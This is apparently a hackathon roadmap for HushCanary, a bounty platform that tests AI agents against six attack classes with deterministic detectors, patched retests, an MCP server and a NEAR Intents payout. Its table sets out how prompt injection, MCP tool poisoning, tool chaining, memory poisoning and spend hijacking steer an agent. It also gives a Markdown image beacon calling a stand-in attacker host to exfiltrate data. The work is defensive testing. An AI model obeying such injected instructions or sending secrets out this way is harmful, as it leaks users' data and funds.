# HushCanary v4 Roadmap — Real AI-Agent Attack Classes, MCP Server & NEAR Gate 2

**Target Hackathon:** BNB Privacy Hackathon (NEAR Intents $10,000 track) — closes **Sat 16 Jan 2027, 12:59 AM WAT**.  
**Core Principle:** Build a genuinely useful, production-grade AI-agent security bounty platform—never a toy demo. Every attack class must be **real, code-verified (`rules.py` 5+5), patched-retestable, and benchmarked** with zero fabricated numbers so both human judges and automated AI-agent hackathon judges verify every single claim end to end.

---

## Stage 1 — 6 Real-World AI-Agent Attack Classes (Beyond Prompt Injection)

Move HushCanary past generic prompt injection by making **Attack Class** a first-class concept across the verifier (`rules.py`), target fixtures, `/judge`, `/benchmarks`, and the MCP server.

Every attack class ships with:
1. **Vulnerable target behavior** (reproduces `≥ 3/5` attack hits under `rules.py`).
2. **Patched target behavior** (`0/5` hits — verified via the automatic Patched-Target Retest).
3. **Harmless lookalike controls** (`0/5` control hits — proves zero false alarms).
4. **Deterministic code predicate** in `rules.py` (never LLM-as-a-judge).

| # | Attack Class ID | Real-World Flaw Exposed | Deterministic `rules.py` Signal | Patch Mechanism Verified |
|---|---|---|---|---|
| 1 | `indirect_prompt_injection` | Malicious instructions hidden inside untrusted customer notes, emails, or retrieved docs hijack tool calls | Unauthorized tool invocation or canary exfiltration triggered from untrusted data | Data/instruction boundary + strict recipient/tool allowlist |
| 2 | `mcp_tool_poisoning` | Malicious or rug-pulled MCP tool description/metadata steers the agent to read secrets or invoke another tool silently | Agent reads restricted secret file / calls secondary tool referenced only in poisoned tool schema | Schema sanitization + tool-capability scoping + pinned tool hashes |
| 3 | `cross_tool_escalation` | **Confused deputy:** chaining two individually-allowed low-risk tools (e.g., `read_internal_doc` → `post_public_comment` / `send_webhook`) to cross a trust boundary | Internal canary flows from private-read tool into public-write tool within the same trace | Taint tracking / output-channel policy separating private reads from public sinks |
| 4 | `side_channel_exfiltration` | Secret exfiltration disguised via Base64/hex encoding, URL query parameters, or Markdown image beacons (`![](https://attacker/?d=...)`) | Decoded/normalized canary or secret fragment appears in outbound URL, query param, or encoded payload | Egress domain allowlist + encoded-canary/beacon redaction & blocking |
| 5 | `memory_state_poisoning` | **Persistent hijack:** Turn 1 injects a malicious rule into agent memory/notes; a completely benign Turn 2 triggers the unauthorized action | Benign Turn 2 executes forbidden tool or leaks canary because of poisoned Turn 1 state | Memory write sanitization + untrusted-source tagging before Turn 2 execution |
| 6 | `financial_spend_hijack` | Tricking a wallet/payment-capable agent into swapping recipient addresses, splitting transfers, or exceeding spend caps | Outbound transfer targets non-allowlisted address or exceeds configured max atomic cap | Hard deterministic spend cap + destination allowlist enforced outside the model |

### UI & API Integration for Stage 1
- Add `attack_class` field to scenarios, run records, `/api/judge/run`, and `/api/judge/runs`.
- On `/judge`, add clean **Attack Class** filter/presets so any judge or researcher can test all 6 classes in one click (or write a custom scenario for any class).
- On `/benchmarks`, group results **by Attack Class** (showing vulnerable reproduction rate, patched-target block rate, harmless control false-alarm rate, and `rules.py` digest for each class).

---

## Stage 2 — `hushcanary-mcp` Server (Use HushCanary Directly Inside Coding Agents)

Ship a real, runnable **Model Context Protocol (MCP) server** (`app/mcp_server.py` + CLI entrypoint `python -m app.mcp_server` and docs for Cursor, Claude Code, Codex, and Windsurf) so developers and security researchers can test their own AI/MCP agents directly from their coding workflow.

### MCP Tools to Expose
1. `hushcanary_list_attack_classes` — Returns all 6 supported attack classes, descriptions, success conditions, and example payloads.
2. `hushcanary_list_targets` — Lists available demo/local targets and external-target allowlist rules.
3. `hushcanary_run_judge` — Runs the deterministic `5+5` attack + control suite (`target_id`, `attack_class`, `scenario_content`, `claimed_success`) and returns structured JSON: verdict (`CONFIRMED` / `NOT CONFIRMED`), `5+5` hit counts, `patched_retest` result, `rules.py` digest, run permalink, and confidential receipt summary.
4. `hushcanary_get_run` — Fetches a persisted run record by ID (including full evidence trace and patched-target retest).
5. `hushcanary_get_receipt` — Fetches a confidential receipt by ID (verifying `payer` is never exposed).

### Verification Requirements for Stage 2
- Automated `pytest` integration tests exercising MCP `tools/list` and `tools/call` end to end (confirming a real `CONFIRMED` run + `BLOCKED` patched retest over MCP stdio transport).
- Copy-paste MCP config snippet in `README.md` + a dedicated `/mcp` or landing-page section showing how developers plug HushCanary into Cursor / Claude Code in 30 seconds.

---

## Stage 3 — Real Multi-Class Benchmarking (Offline + Live LLM Proof)

Prove that every single one of the 6 attack classes is real—not marketing copy:

1. **Offline Deterministic Baseline (`k=3`):**
   - Run all 6 attack classes (vulnerable + patched + harmless lookalikes) and commit the real output JSON/CSV under `benchmarks/results/`.
   - Target bar: `100%` vulnerable confirmation on seeded flaws, `0%` patched false alarms, `0%` harmless control hits, `100%` repeat agreement.
2. **Live Production-Model Benchmark (`deepseek-flash`, `k=3`):**
   - Run the expanded 6-class suite locally against **normal production `deepseek-flash`** (real companies deploy normal aligned models, so demonstrating real failures on an aligned model is more credible to judges than attacking an uncensored model).
   - Log exact prompt tokens, completion tokens, latency, per-class pass/fail (including any honest misses!), and measured USD cost.
   - Commit the real JSON/CSV under `benchmarks/results/` and render it live on `/benchmarks` with direct GitHub blob links.

---

## Stage 4 — NEAR Gate 2 (Real Confidential NEAR Intents Settlement)

Elevate the **Privacy / NEAR Intents ($10k track)** score from `5/10` to `9+/10`:
- Use a dedicated NEAR mainnet owner account (`NEAR_OWNER_ACCOUNT_ID`, `NEAR_OWNER_KEY_PATH`, strict `NEAR_PHASE2_MAX_ATOMIC` cap).
- Execute one real, tiny confidential payout on `bsc` USDC/USDT (`18` decimals) via NEAR Intents (`https://api.agentsonintents.com`), verifying `details.min_amount` first.
- Record the real, explorer-verifiable `intent_id` + deposit/settlement proof while keeping `payer` absent by design on the receipt.
- Showcase that verified mainnet confidential receipt in `/receipts`, `/`, and `README.md` while keeping the public interactive `/judge` sandbox safely on the clearly labelled `MOCK` rail (preventing wallet drain by random visitors).

---

## Stage 5 — AI-Agent Judge & Human Judge Anti-Filter Checklist

Many hackathon evaluations now run **automated AI-agent judges** before human finalists are chosen. Do not submit until every box below is verified green:

- [ ] **Repo Public (`drizzy765/HushCanary`):** `GitHub ↗` links and every `/benchmarks` JSON + `rules.py` blob link return HTTP `200`.
- [ ] **README Scannable in 10 Seconds:** Clear problem/solution, live Vercel URL, architecture diagram, 60-second local quickstart, MCP setup snippet, real benchmark table linked to committed JSON files, and real NEAR Intents receipt proof.
- [ ] **Zero Cold Starts:** Free 5-minute keep-warm ping active on `https://hushcanary.onrender.com/health` (UptimeRobot or cron-job.org).
- [ ] **Persistent Storage Live:** `DATABASE_URL` wired on Render so `/runs`, `/receipts`, and `/judge/runs/{id}` survive restarts.
- [ ] **Zero Console / Hydration / 404 Errors:** Headless Chromium pass across `/`, `/judge`, `/runs`, `/receipts`, `/benchmarks`, and `/judge/runs/{id}` at `1440×900` and `390×844`.
- [ ] **100% Honest Numbers:** Zero fabricated metrics, zero unbacked claims, every caveat stated plainly.
- [ ] **Final Demo Video (2–3 min) & X Launch Post:** Shows live MCP run in IDE → Live Judge 5+5 verification → Patched-target `BLOCKED` retest → Real NEAR Intents confidential receipt.
